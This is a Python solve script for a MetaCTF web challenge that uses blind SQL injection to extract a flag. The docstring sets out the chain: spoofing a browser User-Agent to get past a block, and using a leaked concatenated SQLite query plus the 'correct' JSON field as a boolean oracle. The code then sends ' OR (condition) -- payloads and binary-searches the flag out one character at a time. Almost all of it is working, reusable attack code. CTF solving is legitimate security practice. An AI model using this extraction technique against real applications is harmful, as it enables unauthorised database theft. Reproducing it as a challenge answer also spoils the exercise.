#!/usr/bin/env python3
"""Super Quick Logic Invitational (MetaCTF Web) — blind SQL injection.

Chain
-----
1. The app returns 403 "Access Denied" for curl/python-requests User-Agents.
   A browser UA bypasses it.
2. The "logic game" checks answers with a SQLite query built by concatenation:
       SELECT * FROM problems WHERE id = <id> AND answer = '<answer>'
   A single quote causes a 500 that leaks the exact query.
3. The `correct` boolean in the JSON response is a blind boolean oracle:
       answer = ' OR (<condition>) --
   evaluates the parenthesised condition (the trailing `--` neutralises the
   closing quote).
4. Problem 201's answer ("What is the flag for this CTF challenge?") is the
   flag. We extract it char-by-char with unicode() binary search.
"""
import argparse
import re

import requests


def solve(target):
    base = target.rstrip("/")
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                      "AppleWebKit/537.36 Chrome/126.0 Safari/537.36"
    })

    def get_csrf():
        r = s.get(base + "/game")
        m = re.search(r'name="csrf_token" value="([^"]+)"', r.text)
        return m.group(1)

    csrf = get_csrf()

    def oracle(cond):
        payload = f"' OR ({cond}) --"
        r = s.post(base + "/submit", data={"answer": payload, "csrf_token": csrf})
        try:
            return bool(r.json().get("correct"))
        except Exception:
            return False

    def get_int(expr, lo, hi):
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if oracle(f"{expr} >= {mid}"):
                lo = mid
            else:
                hi = mid - 1
        return lo

    ans_expr = "(SELECT answer FROM problems WHERE id=201)"
    length = get_int(f"length({ans_expr})", 0, 300)

    flag = ""
    for pos in range(1, length + 1):
        flag += chr(get_int(f"unicode(substr({ans_expr},{pos},1))", 32, 126))

    # verify
    hexflag = flag.encode().hex().upper()
    if not oracle(f"hex({ans_expr}) = '{hexflag}'"):
        raise RuntimeError("extraction verification failed")

    print(f"[+] FLAG: {flag}")
    return flag


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://4szo0f9w.chals.mctf.io/")
    args = p.parse_args()
    solve(args.target)
